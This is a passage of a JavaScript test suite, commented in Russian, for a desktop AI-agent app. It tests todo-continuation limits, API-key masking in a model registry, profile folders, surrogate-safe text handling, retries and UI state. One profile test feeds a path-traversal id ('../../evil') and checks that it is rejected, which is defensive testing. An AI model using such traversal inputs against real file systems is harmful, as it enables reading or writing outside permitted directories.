  // в финальном ответе нет «служебных» подсказок, только текст агента
  assert.ok(!out.includes('Служебное сообщение'));
  assert.ok(events.some((e) => e.type === 'done'));
  // SSE-события todos для живого отображения плана в UI
  const todoEvs = events.filter((e) => e.type === 'todos');
  assert.ok(todoEvs.length >= 4, 'событий todos: ' + todoEvs.length);
  assert.deepEqual(todoEvs[todoEvs.length - 1].todos.map((t) => [t.id, t.done]), [[1, true], [2, true]]);
});

test('agent: todo-подсказки уважают вопрос пользователю и имеют предел (без бесконечного цикла)', async () => {
  const dir = tmp('todo-limit');
  const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
  await registry.init();
  // Вариант 1: модель задала вопрос в тексте — принудительно не продолжаем
  const qSession = { id: 'sess-todo-q', messages: [], workspace: dir, todos: [{ id: 1, text: 'Шаг', done: false }] };
  let qCalls = 0;
  const qEngine = { model: 'mock-q', contextLength: 100000, async chat() { qCalls++; return { content: 'Продолжить с шага 2?', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} }; } };
  const qAgent = new Agent({ engine: qEngine, registry, memory: null });
  const qOut = await qAgent.run({ session: qSession, userMessage: 'делай', onEvent: () => {} });
  assert.match(String(qOut), /Продолжить с шага 2\?/);
  assert.equal(qCalls, 1, 'вопрос пользователю — осознанная остановка, лишних вызовов нет');

  // Вариант 2: модель упорно игнорирует todo — после лимита подсказок ход завершается с предупреждением
  // пользователь явно просит продолжить — старый незакрытый план снова актуален
  const session = { id: 'sess-todo-limit', messages: [], workspace: dir, todos: [{ id: 1, text: 'Невыполненный шаг', done: false }] };
  let calls = 0;
  const engine = { model: 'mock-limit', contextLength: 100000, async chat() { calls++; return { content: `Готово, попытка ${calls}.`, reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} }; } };
  const agent = new Agent({ engine, registry, memory: null });
  const events = [];
  const out = await agent.run({ session, userMessage: 'продолжай, доделай задачу', onEvent: (e) => events.push(e) });
  assert.equal(calls, 5, '1 ответ + 4 подсказки todo (MAX_TODO_CONTINUES) = 5 вызовов модели');
  assert.match(String(out), /попытка 5/);
  const note = events.find((e) => e.type === 'note' && /В плане todo остались незавершённые задачи/.test(e.text));
  assert.ok(note, 'пользователь предупреждён о незакрытых задачах');
  assert.match(note.text, /#1 Невыполненный шаг/);
  assert.ok(events.some((e) => e.type === 'done'));

  // Вариант 3: старые незакрытые todo не перехватывают новый несвязанный вопрос
  let calls2 = 0;
  const engine2 = { model: 'mock-unrelated', contextLength: 100000, async chat() { calls2++; return { content: 'Готово: 2 + 2 = 4.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} }; } };
  const agent2 = new Agent({ engine: engine2, registry, memory: null });
  const events2 = [];
  const session2 = { id: 'sess-todo-unrelated', messages: [], workspace: dir, todos: [{ id: 1, text: 'Старый незакрытый шаг', done: false }] };
  const out2 = await agent2.run({ session: session2, userMessage: 'Сколько будет 2+2?', onEvent: (e) => events2.push(e) });
  assert.match(String(out2), /2 \+ 2 = 4/);
  assert.equal(calls2, 1, 'старый план не должен навязываться при новом вопросе');
  assert.ok(!events2.some((e) => e.type === 'note' && /В плане todo/.test(e.text)));
});

test('models: реестр моделей — добавление, маскирование ключей, обновление без потери ключа, удаление', async () => {
  const dir = tmp('models');
  const store = new ModelStore(dir);
  await store.init();
  assert.deepEqual(store.list(), []);
  const a = await store.add({ name: 'Локальная', type: 'local', baseUrl: 'http://localhost:8080/v1', model: 'qwen4', apiKey: 'sk-secret-1111' });
  assert.equal(a.baseUrl, 'http://localhost:8080', '/v1 отрезается normalizeBaseUrl');
  assert.ok(a.id);
  const pub = maskModel(a);
  assert.equal(pub.apiKey, undefined, 'ключ не отдаётся наружу');
  assert.equal(pub.hasApiKey, true);
  assert.equal(pub.apiKeyHint, '••••1111');
  assert.ok(!JSON.stringify(store.publicList()).includes('sk-secret-1111'));
  // обновление: пустой apiKey — не менять; clearApiKey — очистить
  let upd = await store.update(a.id, { name: 'Переименована', apiKey: '' });
  assert.equal(upd.name, 'Переименована');
  assert.equal(upd.apiKey, 'sk-secret-1111');
  upd = await store.update(a.id, { clearApiKey: true });
  assert.equal(upd.apiKey, '');
  upd = await store.update(a.id, { apiKey: 'sk-new-2222', type: 'cloud', baseUrl: 'https://api.example.com/v1' });
  assert.equal(upd.type, 'cloud');
  assert.equal(upd.apiKey, 'sk-new-2222');
  assert.equal(upd.baseUrl, 'https://api.example.com');
  // ошибки валидации
  await assert.rejects(() => store.add({ type: 'local', baseUrl: '' }), /адрес API/i);
  // персистентность
  const store2 = new ModelStore(dir);
  await store2.init();
  assert.equal(store2.list().length, 1);
  assert.equal(store2.get(a.id).apiKey, 'sk-new-2222');
  assert.equal(await store2.remove(a.id), true);
  assert.equal(await store2.remove('nope'), false);
  const store3 = new ModelStore(dir);
  await store3.init();
  assert.equal(store3.list().length, 0);
});

test('models: миграция старых настроек local/cloud в реестр (ключи и активная модель)', async () => {
  const dir = tmp('models-migrate');
  const store = new ModelStore(dir);
  await store.init();
  const legacy = {
    mode: 'cloud',
    local: { baseUrl: 'http://localhost:8080', model: 'qwen4', apiKey: 'sk-local-aaaa' },
    cloud: { baseUrl: 'https://api.deepseek.com', model: 'deepseek-chat', apiKey: 'sk-cloud-bbbb' },
  };
  const activeId = await migrateLegacyModels(legacy, store);
  assert.ok(activeId);
  assert.equal(store.list().length, 2);
  const local = store.list().find((m) => m.type === 'local');
  const cloud = store.list().find((m) => m.type === 'cloud');
  assert.equal(local.model, 'qwen4');
  assert.equal(local.apiKey, 'sk-local-aaaa');
  assert.equal(cloud.model, 'deepseek-chat');
  assert.equal(cloud.apiKey, 'sk-cloud-bbbb');
  assert.equal(activeId, cloud.id, 'активна облачная модель (mode=cloud)');
  // повторная миграция при непустом реестре ничего не делает
  assert.equal(await migrateLegacyModels(legacy, store), null);
  assert.equal(store.list().length, 2);
  // пустые облачные поля + mode=local → только локальная модель
  const dir2 = tmp('models-migrate2');
  const store2 = new ModelStore(dir2);
  await store2.init();
  const id2 = await migrateLegacyModels({ mode: 'local', local: { baseUrl: 'http://localhost:8080', model: 'qwen4', apiKey: 'sk-1' }, cloud: { baseUrl: 'https://api.openai.com', model: null, apiKey: '' } }, store2);
  assert.equal(store2.list().length, 1);
  assert.equal(store2.list()[0].type, 'local');
  assert.equal(id2, store2.list()[0].id);
  // плоский старый формат
  const dir3 = tmp('models-migrate3');
  const store3 = new ModelStore(dir3);
  await store3.init();
  const id3 = await migrateLegacyModels({ baseUrl: 'http://127.0.0.1:1234/v1', model: 'llama', apiKey: 'sk-flat' }, store3);
  assert.equal(store3.list().length, 1);
  assert.equal(store3.get(id3).model, 'llama');
  assert.equal(store3.get(id3).apiKey, 'sk-flat');
});

test('profiles: реестр профилей — default защищён, создание/переименование/активация/удаление, папки данных', async () => {
  const dir = tmp('profiles');
  const store = new ProfileStore(dir);
  await store.init();
  assert.equal(store.list().length, 1);
  assert.equal(store.activeId, DEFAULT_PROFILE_ID);
  assert.equal(store.rootFor(DEFAULT_PROFILE_ID), dir, 'default использует корень приложения (data/ остаётся на месте)');
  const p = await store.add({ name: '  Работа   и проекты  ' });
  assert.equal(p.name, 'Работа и проекты');
  assert.ok(/^p-[a-z0-9-]+$/.test(p.id));
  const pRoot = store.rootFor(p.id);
  assert.ok(pRoot.startsWith(path.join(dir, 'data', 'profiles')), 'папка профиля внутри data/profiles');
  assert.notEqual(pRoot, dir);
  await assert.rejects(() => store.add({ name: '   ' }), /название/i);
  assert.throws(() => store.rootFor('../../evil'), /Некорректный id/);
  await store.rename(p.id, 'Учёба');
  assert.equal(store.get(p.id).name, 'Учёба');
  await store.setActive(p.id);
  assert.equal(store.activeId, p.id);
  await assert.rejects(() => store.remove(DEFAULT_PROFILE_ID), /нельзя/);
  await store.remove(p.id);
  assert.equal(store.activeId, DEFAULT_PROFILE_ID, 'после удаления активного — откат на default');
  assert.equal(store.list().length, 1);
  // персистентность
  const store2 = new ProfileStore(dir);
  await store2.init();
  assert.equal(store2.list().length, 1);
  assert.equal(store2.get(DEFAULT_PROFILE_ID).isDefault, true);
  const p2 = await store2.add({ name: 'Второй' });
  const store3 = new ProfileStore(dir);
  await store3.init();
  assert.equal(store3.list().length, 2);
  assert.equal(store3.get(p2.id).name, 'Второй');
});

function loneSurrogateCount(str) {
  let n = 0;
  for (let i = 0; i < str.length; i++) {
    const c = str.charCodeAt(i);
    if (c >= 0xD800 && c <= 0xDBFF) {
      const next = i + 1 < str.length ? str.charCodeAt(i + 1) : 0;
      if (next >= 0xDC00 && next <= 0xDFFF) { i++; continue; }
      n++;
    } else if (c >= 0xDC00 && c <= 0xDFFF) n++;
  }
  return n;
}

test('textsafe: обрезка строк не разрывает суррогатные пары (эмодзи), одиночные заменяются на U+FFFD', () => {
  const EMO = '\uD83D\uDE00'; // 😀
  const s = 'a'.repeat(119) + EMO + 'b'.repeat(10); // высокий суррогат на индексе 119, младший — 120
  // slice(0, 120) отрезал бы младший суррогат и оставил одиночный высокий
  assert.equal(s.slice(0, 120).charCodeAt(119), 0xD83D, 'обычный slice действительно ломает пару');
  assert.equal(sliceSafe(s, 120), 'a'.repeat(119));
  assert.equal(loneSurrogateCount(sliceSafe(s, 120)), 0);
  assert.equal(sliceSafe(s, 121), 'a'.repeat(119) + EMO);
  assert.equal(sliceSafe(s, 500), s, 'если строка короче лимита — возвращается целиком');
  // хвост: slice(-11) начался бы с младшего суррогата
  assert.equal(s.slice(-11).charCodeAt(0), 0xDE00, 'обычный slice(-11) ломает пару');
  assert.equal(tailSafe(s, 12), EMO + 'b'.repeat(10));
  assert.equal(tailSafe(s, 11), 'b'.repeat(10));
  assert.equal(loneSurrogateCount(tailSafe(s, 11)), 0);
  assert.equal(tailSafe('short', 50), 'short');
  // диапазон
  assert.equal(sliceRangeSafe(s, 119, 121), EMO);
  assert.equal(sliceRangeSafe(s, 120, 123), 'bb', 'начало на младшем суррогате сдвигается вправо (без одиночного суррогата)');
  assert.equal(loneSurrogateCount(sliceRangeSafe('x' + EMO + 'y', 0, 2)), 0, 'конец на высоком суррогате сдвигается влево');
  assert.equal(sliceRangeSafe('x' + EMO + 'y', 0, 2), 'x');
  // sanitize: валидные пары сохраняются, одиночные заменяются
  assert.equal(sanitizeSurrogates('ok ' + EMO + ' ✅ ёлка'), 'ok ' + EMO + ' ✅ ёлка');
  assert.equal(hasSurrogates('обычный текст'), false);
  assert.equal(hasSurrogates('a' + EMO), true);
  assert.equal(sanitizeSurrogates('cut \uD83D end'), 'cut \uFFFD end');
  assert.equal(sanitizeSurrogates('\uDE00y'), '\uFFFDy');
  assert.equal(sanitizeSurrogates('a\uD83D'), 'a\uFFFD');
  assert.equal(sanitizeSurrogates(null), null);
  // глубокий вариант и JSON
  const deep = sanitizeDeep({ a: ['x\uD83D', 7, null, { b: '\uDE00y' }], n: 5 });
  assert.equal(deep.a[0], 'x\uFFFD');
  assert.equal(deep.a[3].b, '\uFFFDy');
  assert.equal(deep.n, 5);
  assert.equal(safeJsonStringify({ t: 'cut \uD83D' }), '{"t":"cut \uFFFD"}');
  assert.equal(loneSurrogateCount(JSON.parse(safeJsonStringify({ t: 'pair ' + EMO + ' + \uD83D' })).t), 0);
});

test('engine: одиночные суррогаты в messages/tools заменяются до отправки — движок не отвечает HTTP 400', async () => {
  const http = require('http');
  const EMO = '\uD83D\uDE00';
  const requests = [];
  const srv = http.createServer((req, res) => {
    const chunks = [];
    req.on('data', (c) => chunks.push(c));
    req.on('end', () => {
      const raw = Buffer.concat(chunks).toString('utf8');
      const json = JSON.parse(raw);
      requests.push({ raw, json });
      if (/STREAM_LONE/.test(raw)) {
        // потоковый ответ с одиночным суррогатом: строка содержит \uD83D без младшего, JSON.stringify
        // экранирует его как "\ud83d" (именно такой ответ движок может прислать, оборвав эмодзи)
        res.writeHead(200, { 'Content-Type': 'text/event-stream; charset=utf-8' });
        res.write('data: ' + JSON.stringify({ choices: [{ delta: { content: 'x\uD83D y' }, finish_reason: null }] }) + '\n\n');
        res.write('data: ' + JSON.stringify({ choices: [{ delta: {}, finish_reason: 'stop' }], usage: { prompt_tokens: 3, completion_tokens: 3 } }) + '\n\n');
        res.write('data: [DONE]\n\n');
        res.end();
        return;
      }
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ choices: [{ message: { content: 'ok' }, finish_reason: 'stop' }], usage: { prompt_tokens: 1, completion_tokens: 1 } }));
    });
  });
  await new Promise((resolve) => srv.listen(0, '127.0.0.1', resolve));
  const port = srv.address().port;
  try {
    const engine = new Engine({ baseUrl: `http://127.0.0.1:${port}`, model: 'test-model' });
    const res = await engine.chat({
      messages: [
        { role: 'system', content: 'sys' },
        // классический случай: результат инструмента/сообщение обрезали посреди эмодзи
        { role: 'user', content: 'emoji cut [\uD83D] and low [\uDE00] and ok ' + EMO },
        { role: 'assistant', content: null, tool_calls: [{ id: 'c1', type: 'function', function: { name: 'run', arguments: '{"x":"\uD83D"}' } }] },
        { role: 'tool', tool_call_id: 'c1', content: [{ type: 'text', text: 'big \uD83D' }, { type: 'image_url', image_url: { url: 'data:image/png;base64,AAA' } }] },
      ],
      tools: [{ type: 'function', function: { name: 'run', description: 'desc \uD83D', parameters: { type: 'object', properties: { x: { type: 'string', description: '\uDE00' } } } } }],
      onDelta: () => {},
    });
    assert.equal(res.content, 'ok');
    assert.equal(requests.length, 1);
    const { raw, json } = requests[0];
    assert.equal(json.stream, true);
    // в сыром теле запроса нет escape-последовательностей одиночных суррогатов (именно на них падает Python с HTTP 400)
    assert.ok(!/\\u[dD][89abAB][0-9a-fA-F]{2}/.test(raw), 'в теле нет \\ud83d-подобных escape');
    assert.ok(!/\\u[dD][c-fC-F][0-9a-fA-F]{2}/.test(raw), 'в теле нет \\ude00-подобных escape');
    assert.equal(loneSurrogateCount(raw), 0);
    // валидные эмодзи и текст сохранились, одиночные стали U+FFFD
    assert.equal(json.messages[1].content, 'emoji cut [\uFFFD] and low [\uFFFD] and ok ' + EMO);
    assert.equal(json.messages[2].tool_calls[0].function.arguments, '{"x":"\uFFFD"}');
    assert.equal(json.messages[3].content[0].text, 'big \uFFFD');
    assert.equal(json.messages[3].content[1].image_url.url, 'data:image/png;base64,AAA');
    assert.equal(json.tools[0].function.description, 'desc \uFFFD');
    assert.equal(json.tools[0].function.parameters.properties.x.description, '\uFFFD');

    // ответ движка с одиночным суррогатом тоже очищается (не попадает в сессию и следующие запросы)
    const res2 = await engine.chat({
      messages: [{ role: 'user', content: 'STREAM_LONE' }],
      tools: null,
      onDelta: () => {},
    });
    assert.equal(res2.content, 'x\uFFFD y');
    assert.equal(loneSurrogateCount(res2.content), 0);
  } finally {
    srv.close();
  }
});

test('retry: классификация временных сбоев, backoff, Retry-After и отмена по AbortSignal', async () => {
  const {
    DEFAULT_RETRY, normalizeRetryPolicy, computeRetryDelay, parseRetryAfter,
    isTransientError, isAbortError, withRetries, sleep, formatRetryDelay, describeRetryReason,
  } = require('../src/retry');
  assert.equal(DEFAULT_RETRY.maxRetries, 9);
  assert.deepEqual(normalizeRetryPolicy({ maxRetries: -2, baseDelayMs: 5, maxDelayMs: 2 }), { maxRetries: 0, baseDelayMs: 5, maxDelayMs: 5 });
  const p = { maxRetries: 3, baseDelayMs: 100, maxDelayMs: 500 };
  assert.equal(computeRetryDelay(0, p), 100);
  assert.equal(computeRetryDelay(1, p), 200);
  assert.equal(computeRetryDelay(2, p), 400);
  assert.equal(computeRetryDelay(3, p), 500);
  assert.equal(computeRetryDelay(0, p, 150), 150);
  assert.equal(computeRetryDelay(0, p, 9999), 500);
  assert.equal(parseRetryAfter('2'), 2000);
  assert.equal(parseRetryAfter('0.5'), 500);
  assert.equal(parseRetryAfter('bad'), null);
  assert.ok(parseRetryAfter(new Date(Date.now() + 1000).toUTCString()) > 0);

  const netErr = new TypeError('fetch failed');
  netErr.cause = Object.assign(new Error('read ECONNRESET'), { code: 'ECONNRESET' });
  assert.equal(isTransientError(netErr), true);
  assert.equal(describeRetryReason(netErr), 'сеть: ECONNRESET');
  assert.equal(isTransientError(Object.assign(new Error('429'), { status: 429 })), true);
  assert.equal(isTransientError(Object.assign(new Error('503'), { status: 503 })), true);
  assert.equal(isTransientError(Object.assign(new Error('400'), { status: 400 })), false);
  const tls = new TypeError('fetch failed');
  tls.cause = Object.assign(new Error('self signed certificate'), { code: 'DEPTH_ZERO_SELF_SIGNED_CERT' });
  assert.equal(isTransientError(tls), false, 'ошибки сертификата не повторяем');
  assert.equal(isAbortError(Object.assign(new Error('aborted'), { name: 'AbortError' })), true);
  assert.equal(isTransientError(Object.assign(new Error('aborted'), { name: 'AbortError' })), false);
  assert.equal(formatRetryDelay(250), '250 мс');
  assert.equal(formatRetryDelay(1500), '1,5 с');

  let calls = 0;
  const notices = [];
  const result = await withRetries(async () => {
    calls++;
    if (calls < 3) throw Object.assign(new Error('busy'), { status: 503 });
    return 'ok';
  }, { policy: { maxRetries: 3, baseDelayMs: 1, maxDelayMs: 5 }, onRetry: (i) => notices.push(i) });
  assert.equal(result, 'ok');
  assert.equal(calls, 3);
  assert.equal(notices.length, 2);
  assert.equal(notices[0].attempt, 2);
  assert.equal(notices[0].maxAttempts, 4);
  assert.equal(notices[0].status, 503);
  assert.equal(notices[1].attempt, 3);

  calls = 0;
  await assert.rejects(() => withRetries(async () => {
    calls++;
    throw Object.assign(new Error('bad request'), { status: 400 });
  }, { policy: { maxRetries: 3, baseDelayMs: 1, maxDelayMs: 2 } }), /bad request/);
  assert.equal(calls, 1, 'HTTP 400 не повторяется');

  calls = 0;
  const ac = new AbortController();
  const t0 = Date.now();
  await assert.rejects(() => withRetries(async () => {
    calls++;
    throw Object.assign(new Error('down'), { status: 503 });
  }, {
    signal: ac.signal, policy: { maxRetries: 3, baseDelayMs: 5000, maxDelayMs: 5000 },
    onRetry: () => ac.abort(),
  }), (e) => e.name === 'AbortError');
  assert.equal(calls, 1);
  assert.ok(Date.now() - t0 < 1000, 'отмена прерывает паузу перед повтором');
  await assert.rejects(() => sleep(1000, AbortSignal.abort()), (e) => e.name === 'AbortError');
});

test('engine: проверка подключения listModelsWithRetry повторяет сбои и таймауты (до 5 попыток)', async () => {
  const http = require('http');
  const { listModelsWithRetry, CONNECTION_RETRY } = require('../src/engine');
  const { DEFAULT_RETRY } = require('../src/retry');
  assert.equal(DEFAULT_RETRY.maxRetries, 9, '10 попыток чата по умолчанию');
  assert.equal(CONNECTION_RETRY.maxRetries, 4, '5 попыток проверки подключения');
  let hits = 0;
  const srv = http.createServer((req, res) => {
    hits++;
    if (hits === 1) { res.writeHead(503, { 'Content-Type': 'application/json' }); res.end(JSON.stringify({ error: { message: 'busy' } })); return; }
    if (hits === 2) { res.writeHead(429, { 'Content-Type': 'application/json', 'Retry-After': '0' }); res.end('{}'); return; }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ data: [{ id: 'mock-model', context_length: 4096 }] }));
  });
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  try {
    const engine = new Engine({ baseUrl: `http://127.0.0.1:${srv.address().port}`, model: 'mock-model' });
    const models = await listModelsWithRetry(engine, { timeoutMs: 1000, retry: { maxRetries: 4, baseDelayMs: 1, maxDelayMs: 3 } });
    assert.equal(models.length, 1);
    assert.equal(models[0].id, 'mock-model');
    assert.equal(hits, 3, 'подключение удалось с третьей попытки');

    // Исчерпание 5 попыток: понятная ошибка с числом попыток
    let fails = 0;
    const down = http.createServer((req, res) => { fails++; res.writeHead(502, { 'Content-Type': 'application/json' }); res.end('{"error":"bad gateway"}'); });
    await new Promise((r) => down.listen(0, '127.0.0.1', r));
    try {
      const dead = new Engine({ baseUrl: `http://127.0.0.1:${down.address().port}`, model: 'm' });
      await assert.rejects(() => listModelsWithRetry(dead, { timeoutMs: 1000, retry: { maxRetries: 4, baseDelayMs: 1, maxDelayMs: 3 } }),
        (e) => e.attempts === 5 && /попыток: 5/.test(e.message));
      assert.equal(fails, 5, 'проверка подключения делает 5 попыток');
    } finally { down.closeAllConnections?.(); down.close(); }

    // Зависший сервер: попытка прерывается по таймауту и повторяется
    let hung = 0;
    const slow = http.createServer((req, res) => {
      hung++;
      if (hung === 1) return; // не отвечаем
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ data: [{ id: 'slow-model' }] }));
    });
    await new Promise((r) => slow.listen(0, '127.0.0.1', r));
    try {
      const e2 = new Engine({ baseUrl: `http://127.0.0.1:${slow.address().port}`, model: 'slow-model' });
      const ms = await listModelsWithRetry(e2, { timeoutMs: 200, retry: { maxRetries: 2, baseDelayMs: 1, maxDelayMs: 3 } });
      assert.equal(ms[0].id, 'slow-model');
      assert.equal(hung, 2, 'таймаут повторён');
    } finally { slow.closeAllConnections?.(); slow.close(); }
    const srvSrc = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
    assert.ok(srvSrc.includes('listModelsWithRetry(engine') && srvSrc.includes('listModelsWithRetry(probe'), 'проверка движка и тест подключения используют повторы');
  } finally { srv.closeAllConnections?.(); srv.close(); }
});

test('models: разные модели для суб-агентов и действий (actionModels, resolveEngine, delegate_task.model)', async () => {
  const dir = tmp('action-models');
  try {
    const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
    const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
    await registry.init();
    const used = [];
    const mk = (label, content) => ({ model: label, contextLength: 100000, async chat() { used.push(label); return { content, reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {}, usage: { prompt_tokens: 10, completion_tokens: 5 } }; } });
    const mainE = mk('main', 'MAIN');
    const subE = mk('sub-model', 'SUB');
    const explE = mk('explicit-model', 'EXPL');
    const compE = mk('compress-model', 'SUMMARY');
    const agent = new Agent({
      engine: mainE, registry, memory: null,
      resolveEngine: (action, opts = {}) => {
        if (action === 'compression') return compE;
        if (action === 'subagent') return opts.modelId === 'm-explicit' ? explE : subE;
        return mainE;
      },
    });
    const sub1 = await agent.runSub({ goal: 'подзадача 1', workspace: dir, maxSteps: 1, session: { id: 's1', workspace: dir } });
    assert.equal(sub1.result, 'SUB');
    assert.ok(used.includes('sub-model'), 'суб-агент использует модель действия subagent');
    const sub2 = await agent.runSub({ goal: 'подзадача 2', workspace: dir, maxSteps: 1, modelId: 'm-explicit', session: { id: 's2', workspace: dir } });
    assert.equal(sub2.result, 'EXPL');
    const sum = await agent._summarizeSlice({ slice: [{ role: 'user', content: 'привет' }], prev: '', focusText: '' });
    assert.equal(sum.summary, 'SUMMARY');
    assert.ok(used.includes('compress-model'), 'сжатие использует модель действия compression');
    // delegate_task: параметр model резолвится и передаётся в runSub / фоновый запуск
    const del = require('../src/builtin/agents').find((t) => t.name === 'delegate_task');
    let received = null;
    let bgReceived = null;
    await del.execute({ goal: 'x', model: 'My Model' }, {
      agent: { async runSub(o) { received = o; return { steps: 1, result: 'ok' }; } },
      resolveModelRef: (ref) => (ref === 'My Model' ? 'm-explicit' : null),
    });
    assert.equal(received.modelId, 'm-explicit');
    await del.execute({ goal: 'y', model: 'My Model', background: true }, {
      agent: {},
      resolveModelRef: (ref) => (ref === 'My Model' ? 'm-explicit' : null),
      launchBackgroundSubagent: async (o) => { bgReceived = o; return { id: 'sub-x', status: 'running' }; },
    });
    assert.equal(bgReceived.modelId, 'm-explicit');
    await assert.rejects(() => del.execute({ goal: 'z', model: 'нет такой' }, { agent: {}, resolveModelRef: () => null }), /не найдена/i);

    // Сервер: настройки actionModels, резолвер действий, все точки вызова
    const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
    assert.ok(srv.includes('const ACTION_MODEL_DEFS') && srv.includes('function normalizeActionModels'));
    assert.ok(srv.includes('actionModels: normalizeActionModels(s.actionModels)') && srv.includes('function engineForAction'));
    assert.ok(srv.includes('ctx.registry.resolveModelRef = (ref) => resolveModelId(ref)') && srv.includes('ctx.registry.listSavedModels = () =>'));
    assert.ok(srv.includes('pub.actionModels = publicActionModels(c)') && srv.includes('settings.actionModels = nextActions'));
    assert.ok(srv.includes("engineAction: 'liveChat'") && srv.includes("engineAction: 'cron'") && srv.includes("engineAction: 'background'"));
    assert.ok(srv.includes("engineForAction(ctxNow || currentCtx(), 'goalJudge'"));
    assert.ok(srv.includes("resolveEngine: () => engineForAction(ctx, 'reflection')") && srv.includes("resolveEngine: () => engineForAction(ctx, 'toolforge')") && srv.includes("resolveEngine: () => engineForAction(ctx, 'curator')"));
    assert.ok(srv.includes('profileEngineChat') && srv.includes("engineForAction(c, opts.action || 'assist'"));
    assert.ok(srv.includes('rec.modelId || null') && srv.includes('modelId: reqModel ? reqModel.id : null'));
    for (const [file, marker] of [['src/reflection.js', 'this._engine().chat'], ['src/toolforge.js', 'this._engine().chat'], ['src/curator.js', 'this._engine().chat']]) {
      assert.ok(fs.readFileSync(path.join(ROOT, file), 'utf8').includes(marker), file + ' использует resolveEngine');
    }
    assert.ok(fs.readFileSync(path.join(ROOT, 'src', 'subagents.js'), 'utf8').includes('modelId: r.modelId || null'));

    // UI настроек: секция «Модели для действий»
    const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
    const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
    const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
    assert.ok(html.includes('id="actionModelsList"') && html.includes('Модели для действий'));
    assert.ok(app.includes('const ACTION_MODELS = [') && app.includes('function renderActionModelsUi()') && app.includes('select[data-action-model]'));
    assert.ok(app.includes("key: 'subagent'") && app.includes("key: 'compression'") && app.includes("key: 'curator'") && app.includes("key: 'liveChat'"));
    assert.ok(app.includes('actionModels,') && app.includes('modelsState.actionModels = { ...(set.actionModels'));
    assert.ok(css.includes('.action-models-list') && css.includes('.action-model-row'));
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test('dock: запуск развёрнутым, запоминание вида при выходе и сохранение при переключении сессий', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  const main = fs.readFileSync(path.join(ROOT, 'electron', 'main.js'), 'utf8');
  const preload = fs.readFileSync(path.join(ROOT, 'electron', 'preload.js'), 'utf8');
  const linMainPath = fs.existsSync(path.join(ROOT, 'Linux', 'electron', 'main.js'))
    ? path.join(ROOT, 'Linux', 'electron', 'main.js') : path.join(ROOT, 'electron', 'main.js');
  const linPreloadPath = fs.existsSync(path.join(ROOT, 'Linux', 'electron', 'preload.js'))
    ? path.join(ROOT, 'Linux', 'electron', 'preload.js') : path.join(ROOT, 'electron', 'preload.js');
  const linMain = fs.readFileSync(linMainPath, 'utf8');
  const linPreload = fs.readFileSync(linPreloadPath, 'utf8');
  // По умолчанию — развёрнуто: жёсткого dock-collapsed при загрузке больше нет
  assert.ok(!app.includes("document.body.classList.add('dock', 'dock-collapsed')"), 'не должно быть принудительного сворачивания при старте');
  assert.ok(app.includes("document.body.classList.add('dock');") && app.includes('window.ferstAPI.initialDockCollapsed'));
  assert.ok(app.includes("localStorage.getItem('ferst.dockCollapsed.v1') === '1'") && app.includes("localStorage.setItem('ferst.dockCollapsed.v1', next ? '1' : '0')"));
  // Переключение сессии не меняет вид панели (openSession не вызывает setDockCollapsed)
  const openSessionSrc = app.slice(app.indexOf('async function openSession(id)'), app.indexOf('function newChat()'));
  assert.ok(openSessionSrc.length > 100 && !openSessionSrc.includes('setDockCollapsed'), 'переключение сессии сохраняет текущий вид панели');
  // Electron: состояние хранится в dock-state.json, окно создаётся нужной высоты, IPC сохраняет при каждом переключении
  assert.ok(main.includes("dock-state.json") && main.includes('dockCollapsedPref = false'));
  assert.ok(main.includes('const startHeight = startCollapsed ? COLLAPSED_H : EXPANDED_H;'));
  assert.ok(main.includes("ipcMain.on('ferst:getDockCollapsedSync'") && main.includes('saveDockCollapsedPref(next)'));
  assert.ok(main.includes("app.on('before-quit', (event) => {") && main.includes('saveDockCollapsedPref(loadDockCollapsedPref())'));
  assert.ok(preload.includes('initialDockCollapsed') && preload.includes("ipcRenderer.sendSync('ferst:getDockCollapsedSync')"));
  assert.ok(linMain.includes("dock-state.json") && linPreload.includes('initialDockCollapsed'));
  // Полноэкранный режим не затирает сохранённое состояние свёрнутой панели
  assert.ok(app.includes("preFullscreenCollapsed = document.body.classList.contains('dock-collapsed');") && app.includes("if (preFullscreenCollapsed) document.body.classList.remove('dock-collapsed');"));
  assert.ok(html.includes('id="dockStrip"'));
});

test('session-persistence: атомарная запись сессий, объединение снимков и сброс при закрытии', async () => {
  const { SessionFileWriter } = require('../src/session-persistence');
  const dir = tmp('session-writer');
  const file = path.join(dir, 'sessions', 's1.json');
  try {
    const writer = new SessionFileWriter();
    // 30 параллельных сохранений: на диск должен попасть последний снимок, без временных файлов
    const saves = [];
    for (let i = 1; i <= 30; i++) saves.push(writer.save(file, JSON.stringify({ id: 's1', step: i })));
    await Promise.all(saves);
    assert.deepEqual(JSON.parse(fs.readFileSync(file, 'utf8')), { id: 's1', step: 30 });
    const leftovers = fs.readdirSync(path.dirname(file)).filter((f) => f.includes('.tmp') || /\.\d+\./.test(f));
    assert.deepEqual(leftovers, [], 'временные файлы не остаются');

    // Синхронный сброс: снимок, который ещё пишется асинхронно (медленная ФС), дописывается при выходе
    const slowFile = path.join(dir, 'slow', 's2.json');
    let release;
    const gate = new Promise((r) => { release = r; });
    const slowWriter = new SessionFileWriter({
      fspImpl: {
        mkdir: (...a) => fsp.mkdir(...a),
        rename: (...a) => fsp.rename(...a),
